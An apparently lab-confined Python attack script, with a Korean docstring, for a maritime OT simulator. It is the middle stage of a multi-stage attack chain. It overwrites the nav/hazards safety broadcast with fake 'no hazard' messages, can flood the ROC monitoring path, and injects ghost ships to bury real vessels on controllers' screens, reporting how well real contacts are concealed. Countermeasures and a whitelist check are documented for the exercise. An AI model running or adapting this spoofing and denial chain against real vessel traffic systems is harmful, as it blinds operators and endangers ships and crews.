"""
복합 체인 B단계 — 통신 장악(⑥) + 유령선 은폐(④) — PART B(통신 중계 계층) · 찬민
===============================================================================
합동 시나리오 "통신 마비·위장"에서 손찬민(B)이 맡는 단계.
A(선박 OT) → [B: 통신 장악·은폐] → C(관제·명령 주입) 로 이어지는 체인의 가운데 고리다.

MITRE ATT&CK for ICS : T0814(DoS)/T0826(Loss of Availability) + T0856(Spoof Reporting)/T0832(Manipulation of View)
STRIDE               : Denial of Service + Spoofing

[단계 논리]
  1단계 — 통신 장악 : 안전정보 방송 채널(nav/hazards)을 가짜 '이상 없음'으로 덮어쓴다(토픽 장악).
                     (옵션 --flood: ROC 구독 경로에 flood 를 함께 걸어 관제 화면에 부하)
  2단계 — 유령선 은폐 : 자선 주위에 유령선 다수를 주입해 '진짜 물표'를 가짜 사이에 파묻는다.
                     관제사는 진짜 배/위협을 가짜와 구분하지 못한다 → 실제 사건(C의 명령 주입,
                     혹은 특정 배의 이탈)이 '은폐'된다.

[은폐 지수]
  concealment = 유령선 수 / (유령선 수 + 실제 선박 수)   — 화면 물표 중 가짜 비율.
  1.0 에 가까울수록 진짜가 완전히 파묻힌 것.

[핸드오프]
  이 단계가 만든 '혼란·블라인드' 위에서 C 가 원격 명령 주입(③)/좌초 유도(⑤)를 수행한다.
  → 단독 공격보다 탐지·대응이 어려워진다(심층 공격).

[대책 — 켜면 이 단계가 무력화됨]
  · 화이트리스트(SHIP_WHITELIST) : 미등록 유령선 보고 차단 → 은폐 실패(유령선 0척)
  · 방송 인증 / 전용 채널        : nav/hazards 장악 차단
  · 망 분리(broker2)            : 한 브로커 장악이 전 선박으로 번지지 않음
  --defense-check 로 돌리면 현재 유령선이 걸러지는지(=화이트리스트 ON) 바로 확인한다.

※ 시뮬레이터(docker shipnet) 안에서만 동작. 반드시 attacker 컨테이너에서 실행한다.
※ attacker/ 스크립트 변경 후에는 꼭:  docker compose build attacker

  실행:
    docker compose --profile ship_b up -d --build
    docker compose run --rm attacker python attacker/b_combo_blackout_ghost.py
    docker compose run --rm attacker python attacker/b_combo_blackout_ghost.py --ghosts 8 --seconds 60 --flood
    docker compose run --rm attacker python attacker/b_combo_blackout_ghost.py --no-jam   # 대조군(은폐만)
"""
import os
import sys
import time
import threading
import argparse
import subprocess

import c_common as cc
from b_jam_hazards import jam
import b_ghost_ship

REGISTERED = [s.strip() for s in os.environ.get("REGISTERED_SHIPS", "ship_a,ship_b").split(",") if s.strip()]
LIVE_SEC = float(os.environ.get("GHOST_LIVE_SEC", "6"))   # 이 초 이내 갱신된 보고만 '현재 살아있는' 물표로 센다
HERE = os.path.dirname(os.path.abspath(__file__))
APPROOT = os.path.dirname(HERE) or "."


def _live(v):
    """age 가 없거나 LIVE_SEC 이내면 현재 표시 중인 물표로 본다(직전 실행 잔여 제외)."""
    a = v.get("age") if isinstance(v, dict) else None
    return a is None or a <= LIVE_SEC


def ghost_ids(state):
    return [sid for sid, v in state.items() if sid not in REGISTERED and _live(v)]


def real_ids(state):
    return [sid for sid in state if sid in REGISTERED]


def defense_check(prefix="probe", n=3):
    """유령선 몇 척을 '짧게' 올려보고 ROC에 뜨는지로 화이트리스트(대책) 여부를 판단."""
    print("[대책 점검] 미등록 선박 3척을 3초간 올려 ROC 표시 여부 확인…", flush=True)
    t = threading.Thread(target=b_ghost_ship.run,
                         args=(n, 3, 2.0, "ship_a", prefix, 0.5), daemon=True)
    t.start()
    time.sleep(2)
    try:
        st = cc.get_state()
        shown = len([s for s, v in st.items() if s.startswith(prefix) and _live(v)])
    except Exception:
        shown = -1
    time.sleep(2)
    if shown == 0:
        print("  → 미등록 선박이 ROC에 0척. 화이트리스트(대책 ④) ON 으로 보임 → 은폐 단계는 무력화됩니다.", flush=True)
    elif shown > 0:
        print(f"  → 미등록 선박 {shown}척이 그대로 표시됨. 대책 OFF → 은폐 단계가 작동합니다.", flush=True)
    else:
        print("  → ROC 조회 실패(배/네트워크 확인).", flush=True)
    return shown


def run(ghosts, seconds, radius_nm, center, jam_on, flood_on, watch_interval=3.0):
    print("=" * 64, flush=True)
    print("복합 체인 B단계 — 통신 장악(⑥) + 유령선 은폐(④)", flush=True)
    print("=" * 64, flush=True)

    stop = threading.Event()
    threads = []
    flood_proc = None

    # ---------- 1단계: 통신 장악 ----------
    if jam_on:
        jt = threading.Thread(target=jam, args=(seconds + 8,), kwargs={"stop": stop}, daemon=True)
        jt.start(); threads.append(jt)
        print("[1단계·통신 장악] nav/hazards 안전정보 방송을 가짜 '이상 없음'으로 덮어쓰기 시작", flush=True)
    else:
        print("[대조군] 통신 장악 없음 — 안전정보 방송은 정상", flush=True)

    if flood_on:
        try:
            flood_proc = subprocess.Popen(
                [sys.executable, "attacker/b_blackout.py", "--seconds", str(seconds + 6),
                 "--procs", "8", "--conns", "4", "--size", "65536"], cwd=APPROOT)
            print("[1단계·통신 장악] ROC 구독 경로 flood 동시 가동(관제 화면 부하)", flush=True)
        except Exception as e:
            print(f"  (flood 생략: {e})", flush=True)

    time.sleep(3)

    # ---------- 2단계: 유령선 은폐 ----------
    gt = threading.Thread(target=b_ghost_ship.run,
                          args=(ghosts, seconds, radius_nm, center, "ghost", 1.0), daemon=True)
    gt.start(); threads.append(gt)
    print(f"[2단계·유령선 은폐] 자선({center}) 주위에 유령선 {ghosts}척 주입 — 진짜 물표를 파묻는 중", flush=True)

    # ---------- 관찰: 은폐 지수 ----------
    end = time.time() + seconds
    max_ghost = 0
    max_conceal = 0.0
    samples = 0
    while time.time() < end:
        try:
            st = cc.get_state()
        except Exception:
            st = {}
        g = len(ghost_ids(st))
        r = len(real_ids(st))
        conceal = g / (g + r) if (g + r) else 0.0
        max_ghost = max(max_ghost, g)
        max_conceal = max(max_conceal, conceal)
        samples += 1
        print(f"    t+{int(samples*watch_interval):>3}s  유령선 {g:>2}척 · 실제 {r}척 · "
              f"은폐지수 {conceal:0.2f}", flush=True)
        time.sleep(watch_interval)

    # ---------- 정리 ----------
    stop.set()
    if flood_proc is not None:
        try:
            flood_proc.wait(timeout=10)
        except Exception:
            flood_proc.kill()
    time.sleep(0.5)

    print("", flush=True)
    print("-" * 64, flush=True)
    success = max_ghost > 0
    print(f"[결과] 통신장악={'ON' if jam_on else 'OFF'} flood={'ON' if flood_on else 'OFF'} · "
          f"유령선 최대 {max_ghost}척 · 은폐지수 최대 {max_conceal:0.2f}", flush=True)
    if success:
        print("       → 위장 성공: 화면 물표의 상당수가 가짜 → 진짜 상황이 은폐됨.", flush=True)
        print("       → 이 블라인드/혼란 위에서 C단계(원격 명령 주입·좌초 유도)가 수행된다.", flush=True)
    else:
        print("       → 유령선 0척. 화이트리스트(대책 ④)가 켜져 은폐가 차단됨.", flush=True)
    print("-" * 64, flush=True)
    return {"attack": "combo_blackout_ghost", "jam": jam_on, "flood": flood_on,
            "ghosts_max": max_ghost, "concealment_max": round(max_conceal, 2),
            "registered": REGISTERED}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="복합 체인 B단계 — 통신 장악(⑥) + 유령선 은폐(④)")
    ap.add_argument("--ghosts", type=int, default=6, help="유령선 척수(기본 6)")
    ap.add_argument("--seconds", type=int, default=45, help="단계 지속 시간(초)")
    ap.add_argument("--radius-nm", type=float, default=3.0, help="유령선 분포 반경(해리)")
    ap.add_argument("--center", default="ship_a", help="은폐 대상 자선 id")
    ap.add_argument("--no-jam", action="store_true", help="통신 장악 없이(대조군) 은폐만")
    ap.add_argument("--flood", action="store_true", help="1단계에 ROC flood 동시 가동")
    ap.add_argument("--defense-check", action="store_true", help="화이트리스트(대책) 여부만 빠르게 점검")
    a = ap.parse_args()
    if a.defense_check:
        defense_check()
        sys.exit(0)
    run(a.ghosts, a.seconds, a.radius_nm, a.center, jam_on=not a.no_jam, flood_on=a.flood)
